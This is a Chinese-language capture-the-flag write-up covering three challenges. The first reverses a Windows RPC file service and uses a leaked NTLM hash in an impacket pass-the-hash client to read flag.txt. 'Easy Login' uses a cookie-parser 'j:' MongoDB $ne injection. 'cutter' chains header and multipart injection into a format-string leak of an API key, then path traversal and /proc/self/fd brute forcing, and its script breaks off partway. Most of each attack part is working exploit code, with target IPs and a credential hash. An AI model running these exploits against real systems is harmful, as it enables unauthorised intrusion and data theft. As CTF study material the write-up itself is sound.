 CheckClientSecurityLevel 调用 RpcBindingInqAuthClientW，判断 authLevel >= 6

 也就是 RPC_C_AUTHN_LEVEL_PKT_PRIVACY。

 → 必须开启签名+加密。

 
5.
 用 PDB 还原接口结构

 
-
 用 llvm-pdbutil dump --globals 找到：

 
-
 FileTransfer___RpcServerInterface

 
-
 FileTransfer_v1_0_DispatchTable

 
-
 FileTransfer_ServerRoutineTable

 
-
 通过 PDB 给出的地址，去 .rdata 里解析 _RPC_SERVER_INTERFACE 结构。

 解析方式：

 file_offset = section_file_offset + (VA - image_base - section_VA)

 
-
 从 _RPC_SERVER_INTERFACE 解析到接口 UUID：

 62e00289-44bd-497b-b85f-bc340fbcc2b0 版本 1.0

 
6.
 还原 opnum -> 函数映射

 
-
 FileTransfer_ServerRoutineTable 是函数指针表。

 
-
 读到的顺序即为 opnum：

 
0.
 OpenRemoteFile

 
1.
 ReadFileData

 
2.
 CloseFileHandle

 
3.
 GetFileInfo

 
4.
 ListDirectory

 
5.
 ShutdownServer

 
7.
 解析 MIDL 参数/返回结构

 
-
 PDB 中还有 FileTransfer__MIDL_ProcFormatString 和 FileTransfer_FormatStringOffsetTable。

 
-
 通过偏移表（0x0, 0x3c, 0x84, 0xa8, 0xde, 0x120）定位每个 op 的 NDR 格式。

 
-
 结合返回包实际长度，确认 OpenRemoteFile 的 out 参数是按值返回而不是指针。

 返回结构实际布局：

 [20 bytes ctx_handle]

 [4 bytes padding]

 [8 bytes fileSize]

 [4 bytes error]

 [1 byte return]

 
8.
 XOR 加密逻辑

 
-
 ReadFileData 中明确调用 XOREncryptDecrypt。

 
-
 PDB 可定位 XOR_KEY 全局变量地址，从 .rdata 直接取 16 字节密钥：

 2a7fc3915e348b19d267f428ab76439d

 ———

 总结要点（RPC 逆向得到的核心结论）

 
-
 协议：ncacn_ip_tcp

 
-
 端口优先级：69128 → 62831 → 67540 → 60325 → 63588

 
-
 接口 UUID：62e00289-44bd-497b-b85f-bc340fbcc2b0 v1.0

 
-
 必须 PKT_PRIVACY 认证

 
-
 组成员 SID 必须为 ...-1624

 
-
 opnum 映射固定 0~5

 
-
 ReadFileData 返回数据需要 XOR 解密
```

整理一下得到的信息

```
RPC 服务

协议：ncacn_ip_tcp

端口选择顺序：

 69128 → 62831 → 67540 → 60325 → 63588

接口 UUID：

 62e00289-44bd-497b-b85f-bc340fbcc2b0 v1.0

调用必须：

 PKT_PRIVACY（RPC_AUTHN_LEVEL_PKT_PRIVACY）

 组成员校验：硬编码 SID

 S-1-5-21-3223156632-3195994233-1317593892-1624

RPC 方法（opnum）

 OpenRemoteFile

 ReadFileData

 CloseFileHandle

 GetFileInfo

 ListDirectory

 ShutdownServer

加密

 ReadFileData 会对文件内容 XOR 加密：

 XOR Key => 2a7fc3915e348b19d267f428ab76439d
```

根据题目中的 攻击者曾在系统上创建并配置了一个恶意 FTP 服务 ，试一下 发现可以匿名登录 anonymous

然后在 microsoft 目录下发现 results.txt ，内容是 mimikatz dcsync /all 输出，包含大量 NTLM 哈希

```
SAM Username : Server Backup Operators

Object Security ID : S-1-5-21-3223156632-3195994233-1317593892-1624

Object Relative ID : 1624
```

找到 RPC 要求的 SID 组

理论上可能是要用查询下 Server Backup Operators 组成员吧

但是我环境好像有问题 就把Username提出来猜了几个，发现 svc_dbbackup 是对的

```
from
 
impacket.dcerpc.v5
 
import
 
transport
,
 
rpcrt

import
 
struct

TARGET
=
"116.62.114.4"

PORT
=
62831

DOMAIN
=
"corp.local"

USER
=
"svc_dbbackup"

NTHASH
=
"eb2c652c8e8bfeed348d66ffa98be0d1"

KEY
 
=
 
bytes
.
fromhex
(
'2a7fc3915e348b19d267f428ab76439d'
)

def
 
xor_dec
(
data
):

 
return
 
bytes
(
b
 
^
 
KEY
[
i
 
%
 
16
]
 
for
 
i
,
 
b
 
in
 
enumerate
(
data
))

def
 
ndr_wstring_ref
(
s
):

 
w
 
=
 
s
.
encode
(
"utf-16-le"
)
 
+
 
b
"
\x00\x00
"

 
n
 
=
 
len
(
w
)
//
2

 
stub
 
=
 
struct
.
pack
(
"<III"
,
 
n
,
 
0
,
 
n
)
 
+
 
w

 
if
 
len
(
stub
)
 
%
 
4
:

 
stub
 
+=
 
b
"
\x00
"
*
(
4
-
len
(
stub
)
%
4
)

 
return
 
stub

def
 
open_file
(
dce
,
 
path
):

 
dce
.
call
(
0
,
 
ndr_wstring_ref
(
path
))

 
resp
 
=
 
dce
.
recv
()

 
ctx
 
=
 
resp
[:
20
]
 
# context handle

 
# align to 8

 
fsize
 
=
 
struct
.
unpack_from
(
"<Q"
,
 
resp
,
 
24
)[
0
]

 
err
 
=
 
struct
.
unpack_from
(
"<I"
,
 
resp
,
 
32
)[
0
]

 
ret
 
=
 
resp
[
36
]
 
if
 
len
(
resp
)
 
>
 
36
 
else
 
None

 
return
 
ctx
,
 
fsize
,
 
err
,
 
ret

def
 
read_file
(
dce
,
 
ctx
,
 
offset
,
 
size
):

 
stub
 
=
 
ctx
 
+
 
struct
.
pack
(
"<II"
,
 
offset
,
 
size
)

 
dce
.
call
(
1
,
 
stub
)

 
resp
 
=
 
dce
.
recv
()

 
# 尝试按「无指针 + conformant array」解析

 
off
 
=
 
0

 
maxc
,
 
offc
,
 
act
 
=
 
struct
.
unpack_from
(
"<III"
,
 
resp
,
 
off
);
 
off
 
+=
 
12

 
buf
 
=
 
resp
[
off
:
off
+
act
];
 
off
 
+=
 
act

 
if
 
off
 
%
 
4
:

 
off
 
+=
 
(
4
 
-
 
off
 
%
 
4
)

 
bytes_read
 
=
 
struct
.
unpack_from
(
"<I"
,
 
resp
,
 
off
)[
0
];
 
off
 
+=
 
4

 
err
 
=
 
struct
.
unpack_from
(
"<I"
,
 
resp
,
 
off
)[
0
];
 
off
 
+=
 
4

 
ret
 
=
 
resp
[
off
]
 
if
 
off
 
<
 
len
(
resp
)
 
else
 
None

 
return
 
buf
,
 
bytes_read
,
 
err
,
 
ret
,
 
resp

def
 
main
():

 
t
 
=
 
transport
.
DCERPCTransportFactory
(
f
"ncacn_ip_tcp:
{
TARGET
}
[
{
PORT
}
]"
)

 
t
.
set_credentials
(
USER
,
 
''
,
 
DOMAIN
,
 
lmhash
=
''
,
 
nthash
=
NTHASH
)

 
dce
 
=
 
t
.
get_dce_rpc
()

 
dce
.
set_auth_type
(
rpcrt
.
RPC_C_AUTHN_WINNT
)

 
dce
.
set_auth_level
(
rpcrt
.
RPC_C_AUTHN_LEVEL_PKT_PRIVACY
)

 
dce
.
connect
()

 
dce
.
bind
(
b
'
\x89\x02\xe0\x62\xbd\x44\x7b\x49\xb8\x5f\xbc\x34\x0f\xbc\xc2\xb0\x01\x00\x00\x00
'
)

 
ctx
,
 
fsize
,
 
err
,
 
ret
 
=
 
open_file
(
dce
,
 
r
"C:
\\
Users
\\
Administrator
\\
Desktop
\\
flag.txt"
)

 
print
(
"Open:"
,
 
"fsize="
,
 
fsize
,
 
"err="
,
 
err
,
 
"ret="
,
 
ret
)

 
if
 
err
 
!=
 
0
 
or
 
ret
 
==
 
0
:

 
print
(
"Open failed"
)

 
return

 
data
 
=
 
b
""

 
offset
 
=
 
0

 
toread
 
=
 
min
(
0x400
,
 
fsize
)

 
buf
,
 
n
,
 
err
,
 
ret
,
 
raw
 
=
 
read_file
(
dce
,
 
ctx
,
 
offset
,
 
toread
)

 
print
(
"Read:"
,
 
"bytes="
,
 
n
,
 
"err="
,
 
err
,
 
"ret="
,
 
ret
)

 
if
 
n
 
==
 
0
:

 
print
(
"raw resp:"
,
 
raw
.
hex
())

 
return

 
data
 
+=
 
buf
[:
n
]

 
print
(
xor_dec
(
data
)
.
decode
(
errors
=
'ignore'
))

if
 
__name__
 
==
 
"__main__"
:

 
main
()
```

## Easy Login

```
const
 
$
 
=
 
(
id
)
 
=>
 
document
.
getElementById
(
id
);

const
 
terminalBody
 
=
 
$
(
'terminalBody'
);

const
 
currentUser
 
=
 
$
(
'currentUser'
);

function
 
appendLine
(
className
,
 
text
)
 
{

 
const
 
line
 
=
 
document
.
createElement
(
'div'
);

 
line
.
className
 
=
 
`line 
${
className
}
`
;

 
line
.
textContent
 
=
 
text
;

 
terminalBody
.
appendChild
(
line
);

 
terminalBody
.
scrollTop
 
=
 
terminalBody
.
scrollHeight
;

}

function
 
logRequest
(
method
,
 
path
,
 
body
)
 
{

 
const
 
payload
 
=
 
body
 
?
 
` 
${
JSON
.
stringify
(
body
)
}
`
 
:
 
''
;

 
appendLine
(
'request-line'
,
 
`$ fetch 
${
method
.
toUpperCase
()
}
 
${
path
}${
payload
}
`
);

}

function
 
logResponse
(
status
,
 
json
)
 
{

 
appendLine
(
'meta-line'
,
 
`< status 
${
status
}
 >`
);

 
appendLine
(
'response-line'
,
 
JSON
.
stringify
(
json
));

}

function
 
logError
(
err
)
 
{

 
appendLine
(
'error-line'
,
 
`! error: 
${
err
}
`
);

}

function
 
updateUserLabel
(
username
)
 
{

 
if
 
(
!
username
)
 
{

 
currentUser
.
textContent
 
=
 
'guest'
;

 
currentUser
.
classList
.
add
(
'pill-muted'
);

 
return
;

 
}

 
currentUser
.
textContent
 
=
 
username
;

 
currentUser
.
classList
.
remove
(
'pill-muted'
);

}

async
 
function
 
callApi
(
method
,
 
path
,
 
body
)
 
{

 
try
 
{

 
logRequest
(
method
,
 
path
,
 
body
);

 
const
 
res
 
=
 
await
 
fetch
(
path
,
 
{

 
method
,

 
headers
:
 
{

 
'Content-Type'
:
 
'application/json'

 
},

 
body
:
 
body
 
?
 
JSON
.
stringify
(
body
)
 
:
 
undefined
,

 
credentials
:
 
'same-origin'

 
});

 
const
 
text
 
=
 
await
 
res
.
text
();

 
let
 
json
;

 
try
 
{

 
json
 
=
 
JSON
.
parse
(
text
);

 
}
 
catch
 
{

 
json
 
=
 
{
 
raw
:
 
text
 
};

 
}

 
logResponse
(
res
.
status
,
 
json
);

 
return
 
{
 
res
,
 
json
 
};

 
}
 
catch
 
(
err
)
 
{

 
logError
(
err
);

 
throw
 
err
;

 
}

}

window
.
addEventListener
(
'DOMContentLoaded'
,
 
()
 
=>
 
{

 
$
(
'loginForm'
).
addEventListener
(
'submit'
,
 
async
 
(
e
)
 
=>
 
{

 
e
.
preventDefault
();

 
const
 
username
 
=
 
$
(
'username'
).
value
.
trim
();

 
const
 
password
 
=
 
$
(
'password'
).
value
;

 
if
 
(
!
username
 
||
 
!
password
)
 
{

 
logError
(
'username and password required'
);

 
return
;

 
}

 
try
 
{

 
const
 
{
 
res
,
 
json
 
}
 
=
 
await
 
callApi
(
'post'
,
 
'/login'
,
 
{
 
username
,
 
password
 
});

 
if
 
(
res
.
ok
)
 
{

 
updateUserLabel
(
json
.
username
 
||
 
username
);

 
}

 
}
 
catch
 
(
err
)
 
{

 
console
.
error
(
err
);

 
}

 
});

 
$
(
'btnLogout'
).
addEventListener
(
'click'
,
 
async
 
()
 
=>
 
{

 
try
 
{

 
await
 
callApi
(
'post'
,
 
'/logout'
);

 
updateUserLabel
(
null
);

 
}
 
catch
 
(
err
)
 
{

 
console
.
error
(
err
);

 
}

 
});

 
$
(
'btnMe'
).
addEventListener
(
'click'
,
 
async
 
()
 
=>
 
{

 
try
 
{

 
const
 
{
 
json
 
}
 
=
 
await
 
callApi
(
'get'
,
 
'/me'
);

 
if
 
(
json
 
&&
 
json
.
loggedIn
 
&&
 
json
.
username
)
 
{

 
updateUserLabel
(
json
.
username
);

 
}
 
else
 
{

 
updateUserLabel
(
null
);

 
}

 
}
 
catch
 
(
err
)
 
{

 
console
.
error
(
err
);

 
}

 
});

 
$
(
'btnAdmin'
).
addEventListener
(
'click'
,
 
async
 
()
 
=>
 
{

 
try
 
{

 
await
 
callApi
(
'get'
,
 
'/admin'
);

 
}
 
catch
 
(
err
)
 
{

 
console
.
error
(
err
);

 
}

 
});

 
$
(
'btnVisit'
).
addEventListener
(
'click'
,
 
async
 
()
 
=>
 
{

 
const
 
urlInput
 
=
 
$
(
'visitUrl'
);

 
const
 
url
 
=
 
urlInput
.
value
.
trim
();

 
if
 
(
!
url
)
 
{

 
logError
(
'url is required for /visit'
);

 
return
;

 
}

 
try
 
{

 
await
 
callApi
(
'post'
,
 
'/visit'
,
 
{
 
url
 
});

 
}
 
catch
 
(
err
)
 
{

 
console
.
error
(
err
);

 
}

 
});

});
```

没什么问题

```
import
 
dotenv
 
from
 
'dotenv'
;

import
 
express
,
 
{
 
Request
,
 
Response
,
 
NextFunction
 
}
 
from
 
'express'
;

import
 
cookieParser
 
from
 
'cookie-parser'
;

import
 
{
 
MongoClient
,
 
Db
,
 
Collection
 
}
 
from
 
'mongodb'
;

import
 
crypto
 
from
 
'crypto'
;

import
 
path
 
from
 
'path'
;

import
 
puppeteer
 
from
 
'puppeteer'
;

dotenv
.
config
();

const
 
app
 
=
 
express
();

const
 
PORT
 
=
 
Number
(
process
.
env
.
PORT
)
 
||
 
3000
;

const
 
mongoUri
 
=
 
process
.
env
.
MONGO_URI
 
||
 
process
.
env
.
MONGO_URL
 
||
 
'mongodb://127.0.0.1:27017/easy_login'
;

const
 
dbName
 
=
 
process
.
env
.
MONGO_DB_NAME
 
||
 
'easy_login'
;

const
 
FLAG
 
=
 
process
.
env
.
FLAG
 
||
 
'flag{dummy_flag_for_testing}'
;

const
 
APP_INTERNAL_URL
 
=
 
process
.
env
.
APP_INTERNAL_URL
 
||
 
`http://127.0.0.1:
${
PORT
}
`
;

const
 
ADMIN_PASSWORD
 
=
 
crypto
.
randomBytes
(
16
).
toString
(
'hex'
);

interface
 
UserDoc
 
{

 
username
: 
string
;

 
password
: 
string
;

}

interface
 
SessionDoc
 
{

 
sid
: 
string
;

 
username
: 
string
;

 
createdAt
: 
Date
;

}

interface
 
AuthedRequest
 
extends
 
Request
 
{

 
user
?:
 
{
 
username
: 
string
 
}
 
|
 
null
;

 
collections
?:
 
{

 
users
: 
Collection
<
UserDoc
>
 
|
 
null
;

 
sessions
: 
Collection
<
SessionDoc
>
 
|
 
null
;

 
};

}

let
 
db
: 
Db
 
|
 
null
 
=
 
null
;

let
 
usersCollection
: 
Collection
<
UserDoc
>
 
|
 
null
 
=
 
null
;

let
 
sessionsCollection
: 
Collection
<
SessionDoc
>
 
|
 
null
 
=
 
null
;

const
 
publicDir
 
=
 
path
.
join
(
__dirname
,
 
'../public'
);

async
 
function
 
runXssVisit
(
targetUrl
: 
string
)
:
 
Promise
<
void
>
 
{

 
if
 
(
typeof
 
targetUrl
 
!==
 
'string'
 
||
 
!
/^https?:\/\//i
.
test
(
targetUrl
))
 
{

 
throw
 
new
 
Error
(
'invalid target url'
);

 
}

 
const
 
browser
 
=
 
await
 
puppeteer
.
launch
({

 
headless
: 
true
,

 
args
:
 
[
'--no-sandbox'
,
 
'--disable-setuid-sandbox'
]

 
});

 
try
 
{

 
const
 
page
 
=
 
await
 
browser
.
newPage
();

 
await
 
page
.
goto
(
APP_INTERNAL_URL
 
+
 
'/'
,
 
{

 
waitUntil
:
 
'networkidle2'
,

 
timeout
: 
15000

 
});

 
await
 
page
.
type
(
'#username'
,
 
'admin'
,
 
{
 
delay
: 
30
 
});

 
await
 
page
.
type
(
'#password'
,
 
ADMIN_PASSWORD
,
 
{
 
delay
: 
30
 
});

 
await
 
Promise
.
all
([

 
page
.
click
(
'#loginForm button[type="submit"]'
),

 
page
.
waitForResponse
(

 
(
res
)
 
=>
 
res
.
url
().
endsWith
(
'/login'
)
 
&&
 
res
.
request
().
method
()
 
===
 
'POST'
,

 
{
 
timeout
: 
10000
 
}

 
).
catch
(()
 
=>
 
undefined
)

 
]);

 
await
 
page
.
goto
(
targetUrl
,
 
{
 
waitUntil
:
 
'networkidle2'
,
 
timeout
: 
15000
 
});

 
await
 
new
 
Promise
((
resolve
)
 
=>
 
setTimeout
(
resolve
,
 
5000
));

 
}
 
finally
 
{

 
await
 
browser
.
close
();

 
}

}

async
 
function
 
createSessionForUser
(
user
: 
UserDoc
)
:
 
Promise
<
string
>
 
{

 
if
 
(
!
sessionsCollection
)
 
{

 
throw
 
new
 
Error
(
'sessions collection not initialized'
);

 
}

 
const
 
sid
 
=
 
crypto
.
randomBytes
(
16
).
toString
(
'hex'
);

 
await
 
sessionsCollection
.
insertOne
({

 
sid
,

 
username
: 
user.username
,

 
createdAt
: 
new
 
Date
()

 
});

 
return
 
sid
;

}

app
.
use
(
express
.
json
());

app
.
use
(
express
.
urlencoded
({
 
extended
: 
false
 
}));

app
.
use
(
cookieParser
());

app
.
use
(
express
.
static
(
publicDir
));

async
 
function
 
initMongo
()
:
 
Promise
<
void
>
 
{

 
const
 
client
 
=
 
new
 
MongoClient
(
mongoUri
);

 
await
 
client
.
connect
();

 
db
 
=
 
client
.
db
(
dbName
);

 
usersCollection
 
=
 
db
.
collection
<
UserDoc
>(
'users'
);

 
sessionsCollection
 
=
 
db
.
collection
<
SessionDoc
>(
'sessions'
);

 
let
 
adminUser
 
=
 
await
 
usersCollection
.
findOne
({
 
username
:
 
'admin'
 
});

 
if
 
(
!
adminUser
)
 
{

 
await
 
usersCollection
.
insertOne
({

 
username
:
 
'admin'
,

 
password
: 
ADMIN_PASSWORD

 
});

 
}
 
else
 
{

 
await
 
usersCollection
.
updateOne
(

 
{
 
username
:
 
'admin'
 
},

 
{
 
$set
:
 
{
 
password
: 
ADMIN_PASSWORD
 
}
 
}

 
);

 
}

 
adminUser
 
=
 
await
 
usersCollection
.
findOne
({
 
username
:
 
'admin'
 
});

 
console
.
log
(
`[init] Admin password set to: 
${
ADMIN_PASSWORD
}
`
);

}

async
 
function
 
sessionMiddleware
(
req
: 
AuthedRequest
,
 
res
: 
Response
,
 
next
: 
NextFunction
)
:
 
Promise
<
void
>
 
{

 
const
 
sid
 
=
 
req
.
cookies
?
.
sid
 
as
 
string
 
|
 
undefined
;

 
if
 
(
!
sid
 
||
 
!
sessionsCollection
 
||
 
!
usersCollection
)
 
{

 
req
.
user
 
=
 
null
;

 
return
 
next
();

 
}

 
try
 
{

 
const
 
session
 
=
 
await
 
sessionsCollection
.
findOne
({
 
sid
 
});

 
if
 
(
!
session
)
 
{

 
req
.
user
 
=
 
null
;

 
return
 
next
();

 
}

 
const
 
user
 
=
 
await
 
usersCollection
.
findOne
({
 
username
: 
session.username
 
});

 
if
 
(
!
user
)
 
{

 
req
.
user
 
=
 
null
;

 
return
 
next
();

 
}

 
req
.
user
 
=
 
{
 
username
: 
user.username
 
};

 
return
 
next
();

 
}
 
catch
 
(
err
)
 
{

 
console
.
error
(
'Error in session middleware:'
,
 
err
);

 
req
.
user
 
=
 
null
;

 
return
 
next
();

 
}

}

app
.
use
((
req
: 
AuthedRequest
,
 
_res
: 
Response
,
 
next
: 
NextFunction
)
 
=>
 
{

 
req
.
collections
 
=
 
{

 
users
: 
usersCollection
,

 
sessions
: 
sessionsCollection

 
};

 
next
();

});

app
.
use
(
sessionMiddleware
 
as
 
any
);

app
.
get
(
'/'
,
 
(
_req
: 
AuthedRequest
,
 
res
: 
Response
)
 
=>
 
{

 
res
.
sendFile
(
path
.
join
(
publicDir
,
 
'index.html'
));

});

app
.
post
(
'/login'
,
 
async
 
(
req
: 
AuthedRequest
,
 
res
: 
Response
)
 
=>
 
{

 
const
 
{
 
username
,
 
password
 
}
 
=
 
req
.
body
 
as
 
{
 
username?
: 
unknown
;
 
password?
: 
unknown
 
};

 

 
if
 
(
typeof
 
username
 
!==
 
'string'
 
||
 
typeof
 
password
 
!==
 
'string'
)
 
{

 
return
 
res
.
status
(
400
).
json
({
 
error
:
 
'username and password must be strings'
 
});

 
}

 
if
 
(
!
username
 
||
 
!
password
)
 
{

 
return
 
res
.
status
(
400
).
json
({
 
error
:
 
'username and password required'
 
});

 
}

 
if
 
(
!
usersCollection
)
 
{

 
return
 
res
.
status
(
500
).
json
({
 
error
:
 
'Database not initialized yet'
 
});

 
}

 

 
try
 
{

 
let
 
user
 
=
 
await
 
usersCollection
.
findOne
({
 
username
 
});

 
if
 
(
!
user
)
 
{

 
if
 
(
username
 
===
 
'admin'
)
 
{

 
return
 
res
.
status
(
403
).
json
({
 
error
:
 
'admin user not available'
 
});

 
}

 
await
 
usersCollection
.
insertOne
({
 
username
,
 
password
 
});

 
user
 
=
 
await
 
usersCollection
.
findOne
({
 
username
 
});

 
}

 
if
 
(
!
user
 
||
 
user
.
password
 
!==
 
password
)
 
{

 
return
 
res
.
status
(
401
).
json
({
 
error
:
 
'invalid credentials'
 
});

 
}

 
const
 
sid
 
=
 
await
 
createSessionForUser
(
user
);

 
res
.
cookie
(
'sid'
,
 
sid
,
 
{

 
httpOnly
: 
false
,

 
sameSite
:
 
'lax'

 
});

 
return
 
res
.
json
({

 
ok
: 
true
,

 
sid
,

 
username
: 
user.username

 
});

 
}
 
catch
 
(
err
)
 
{

 
console
.
error
(
'Error in /login:'
,
 
err
);

 
return
 
res
.
status
(
500
).
json
({
 
error
:
 
'internal error'
 
});

 
}

});

app
.
post
(
'/logout'
,
 
async
 
(
req
: 
AuthedRequest
,
 
res
: 
Response
)
 
=>
 
{

 
res
.
clearCookie
(
'sid'
);

 
res
.
json
({
 
ok
: 
true
 
});

});

app
.
get
(
'/me'
,
 
(
req
: 
AuthedRequest
,
 
res
: 
Response
)
 
=>
 
{

 
if
 
(
!
req
.
user
)
 
{

 
return
 
res
.
json
({
 
loggedIn
: 
false
 
});

 
}

 
res
.
json
({

 
loggedIn
: 
true
,

 
username
: 
req.user.username

 
});

});

app
.
get
(
'/admin'
,
 
(
req
: 
AuthedRequest
,
 
res
: 
Response
)
 
=>
 
{

 
if
 
(
!
req
.
user
 
||
 
req
.
user
.
username
 
!==
 
'admin'
)
 
{

 
return
 
res
.
status
(
403
).
json
({
 
error
:
 
'admin only'
 
});

 
}

 
res
.
json
({
 
flag
: 
FLAG
 
});

});

app
.
post
(
'/visit'
,
 
async
 
(
req
: 
Request
,
 
res
: 
Response
)
 
=>
 
{

 
const
 
{
 
url
 
}
 
=
 
req
.
body
 
as
 
{
 
url?
: 
unknown
 
};

 
if
 
(
typeof
 
url
 
!==
 
'string'
)
 
{

 
return
 
res
.
status
(
400
).
json
({
 
error
:
 
'url must be a string'
 
});

 
}

 
try
 
{

 
await
 
runXssVisit
(
url
);

 
return
 
res
.
json
({
 
ok
: 
true
 
});

 
}
 
catch
 
(
err
: 
any
)
 
{

 
console
.
error
(
'XSS bot error:'
,
 
err
);

 
return
 
res
.
status
(
500
).
json
({
 
error
:
 
'bot failed'
,
 
detail
: 
String
(
err
)
 
});

 
}

});

initMongo
()

 
.
then
(()
 
=>
 
{

 
app
.
listen
(
PORT
,
 
()
 
=>
 
{

 
console
.
log
(
`Server listening on port 
${
PORT
}
`
);

 
});

 
})

 
.
catch
((
err
: 
unknown
)
 
=>
 
{

 
console
.
error
(
'Failed to initialize MongoDB:'
,
 
err
);

 
process
.
exit
(
1
);

 
});
```

cookie-parser 有个特性，如果传入的 Cookie 值以 j: 开头，它会自动将后面的内容作为 JSON 进行解析，并将其转换为 JavaScript 对象返回， let adminUser = await usersCollection.findOne({ username: 'admin' }); 一眼丁真 nosql 注入，下一步就是找传参的位置

```
async
 
function
 
sessionMiddleware
(
req
: 
AuthedRequest
,
 
res
: 
Response
,
 
next
: 
NextFunction
)
:
 
Promise
<
void
>
 
{

 
// 这里的 as string 只是 TypeScript 的编译期类型断言，运行时无效

 
const
 
sid
 
=
 
req
.
cookies
?
.
sid
 
as
 
string
 
|
 
undefined
;
 

 
// ...

 
const
 
session
 
=
 
await
 
sessionsCollection
.
findOne
({
 
sid
 
});

 
// ...

}
```

如果在请求中发送 Cookie: sid=j:{"$ne": null} ，在运行时 req.cookies.sid 将不再是一个字符串，而是一个真实的 JavaScript 对象 {"$ne": null}

exp 如下

```
import
 
requests

TARGET_URL
 
=
 
"http://223.6.249.127:10977"

def
 
get_flag
():

 
try
:

 
requests
.
post
(

 
f
"
{
TARGET_URL
}
/visit"
,

 
json
=
{
"url"
:
 
f
"
{
TARGET_URL
}
/"
},

 
timeout
=
20

 
)

 
except
 
requests
.
exceptions
.
RequestException
:

 
pass

 
try
:

 
res
 
=
 
requests
.
get
(

 
f
"
{
TARGET_URL
}
/admin"
,

 
cookies
=
{
"sid"
:
 
'j:{"$ne": "1"}'
},

 
timeout
=
10

 
)

 
print
(
res
.
text
)

 
except
 
requests
.
exceptions
.
RequestException
 
as
 
e
:

 
print
(
e
)

if
 
__name__
 
==
 
"__main__"
:

 
get_flag
()
```

## cutter

```
from
 
flask
 
import
 
Flask
,
 
request
,
 
render_template
,
 
render_template_string

from
 
io
 
import
 
BytesIO

import
 
os

import
 
json

import
 
httpx

app
 
=
 
Flask
(
__name__
)

API_KEY
 
=
 
os
.
urandom
(
32
)
.
hex
()

HOST
 
=
 
'127.0.0.1:5000'

@app.route
(
'/admin'
,
 
methods
=
[
'GET'
])

def
 
admin
():

 
token
 
=
 
request
.
headers
.
get
(
"Authorization"
,
 
""
)

 
if
 
token
 
!=
 
API_KEY
:

 
return
 
'unauth'
,
 
403

 
tmpl
 
=
 
request
.
values
.
get
(
'tmpl'
,
 
'index.html'
)

 
tmpl_path
 
=
 
os
.
path
.
join
(
'./templates'
,
 
tmpl
)

 
if
 
not
 
os
.
path
.
exists
(
tmpl_path
):

 
return
 
'Not Found'
,
 
404

 
tmpl_content
 
=
 
open
(
tmpl_path
,
 
'r'
)
.
read
()

 
return
 
render_template_string
(
tmpl_content
),
 
200

@app.route
(
'/action'
,
 
methods
=
[
'POST'
])

def
 
action
():

 
ip
 
=
 
request
.
remote_addr

 
if
 
ip
 
!=
 
'127.0.0.1'
:

 
return
 
'only localhost'
,
 
403

 
token
 
=
 
request
.
headers
.
get
(
"X-Token"
,
 
""
)

 
if
 
token
 
!=
 
API_KEY
:

 
return
 
'unauth'
,
 
403

 

 
file
 
=
 
request
.
files
.
get
(
'content'
)

 
content
 
=
 
file
.
stream
.
read
()
.
decode
()

 
action
 
=
 
request
.
files
.
get
(
"action"
)

 
act
 
=
 
json
.
loads
(
action
.
stream
.
read
()
.
decode
())

 
if
 
act
[
"type"
]
 
==
 
"echo"
:

 
return
 
content
,
 
200

 
elif
 
act
[
"type"
]
 
==
 
"debug"
:

 
return
 
content
.
format
(
app
),
 
200

 
else
:

 
return
 
'unkown action'
,
 
400

@app.route
(
'/heartbeat'
,
 
methods
=
[
'GET'
,
 
'POST'
])

def
 
heartbeat
():

 
text
 
=
 
request
.
values
.
get
(
'text'
,
 
"default"
)

 
client
 
=
 
request
.
values
.
get
(
'client'
,
 
"default"
)

 
token
 
=
 
request
.
values
.
get
(
'token'
,
 
""
)

 
if
 
len
(
text
)
 
>
 
300
:

 
return
 
"text too large"
,
 
400

 
action
 
=
 
json
.
dumps
({
"type"
 
:
 
"echo"
})

 
form_data
 
=
 
{

 
'content'
:
 
(
'content'
,
 
BytesIO
(
text
.
encode
()),
 
'text/plain'
),

 
'action'
 
:
 
(
'action'
,
 
BytesIO
(
action
.
encode
()),
 
'text/json'
)

 
}

 
headers
 
=
 
{

 
"X-Token"
 
:
 
API_KEY
,

 
}

 
headers
[
client
]
 
=
 
token

 
response
 
=
 
httpx
.
post
(
f
"http://
{
HOST
}
/action"
,
 
headers
=
headers
,
 
files
=
form_data
,
 
timeout
=
10.0
)

 
if
 
response
.
status_code
 
==
 
200
:

 
return
 
response
.
text
,
 
200

 
else
:

 
return
 
f
'action failed'
,
 
500

@app.route
(
'/'
,
 
methods
=
[
'GET'
])

def
 
index
():

 
return
 
render_template
(
'index.html'
)

if
 
__name__
 
==
 
'__main__'
:

 
app
.
run
(
debug
=
False
,
 
host
=
'0.0.0.0'
,
 
port
=
5000
)
```

/heartbeat 伪造 multipart → 打到本地 /action 的 debug 分支 → 泄露 API_KEY → 带 key 打 /admin → 路径穿越任意文件读，但是由于 flag 的位置不在 /flag

```
#!/bin/bash

if
 
[
 -n 
"
$FLAG
"
 
]
;
 
then

 
echo
 
"
$FLAG
"
 > 
"/flag-
$(
cat /dev/urandom 
|
 tr -dc 
'a-f0-9'
 
|
 head -c 32
)
.txt"

 
unset
 FLAG

else

 
echo
 
"flag{testflag}"
 > 
"/flag-
$(
cat /dev/urandom 
|
 tr -dc 
'a-f0-9'
 
|
 head -c 32
)
.txt"

fi

useradd -M ctf

su ctf -c 
'cd /app && python app.py'
```

网上可以查到，在 Linux 中， /proc/self/fd/ 包含了进程当前打开的所有文件描述符。FD 3通常是服务器监听的 Socket。FD 4-10: 通常是当前正在处理请求的输入流（ wsgi.input ）或者因请求体过大而产生的临时缓存文件，所以我们可以爆破 fd 去泄露 flag 内容

但是又有一个问题，我们怎么才能产生大缓存呢？🥸

而是 /heartbeat 解析外部大 multipart/form-data 时生成的临时上传文件 fd，exp 如下

```
#!/usr/bin/env python3

import
 
argparse

import
 
re

import
 
socket

import
 
threading

import
 
time

from
 
typing
 
import
 
Optional
,
 
Tuple

import
 
requests

API_KEY_RE
 
=
 
re
.
compile
(
r
"([a-f0-9]
{64}
)"
)

FLAG_FILE_RE
 
=
 
re
.
compile
(
r
"flag-[a-f0-9]
{32}
\.txt"
)

FLAG_RE
 
=
 
re
.
compile
(
r
"(alictf\{[^}]+\})"
)

def
 
leak_api_key
(
base_url
:
 
str
)
 
->
 
str
:

 
payload
 
=
 
(

 
"
{0.view_functions[admin].__globals__[API_KEY]}
\r\n
"

 
"--x
\r\n
"

 
'Content-Disposition: form-data; name="action"; filename="1"
\r\n
'

 
"
\r\n
"

 
'{"type":"debug"}'

 
)

 
response
 
=
 
requests
.
get
(

 
f
"
{
base_url
}
/heartbeat"
,

 
params
=
{

 
"client"
:
 
"Content-Type"
,

 
"token"
:
 
"multipart/form-data; boundary=x"
,

 
"text"
:
 
payload
,

 
},

 
timeout
=
15
,

 
)

 
response
.
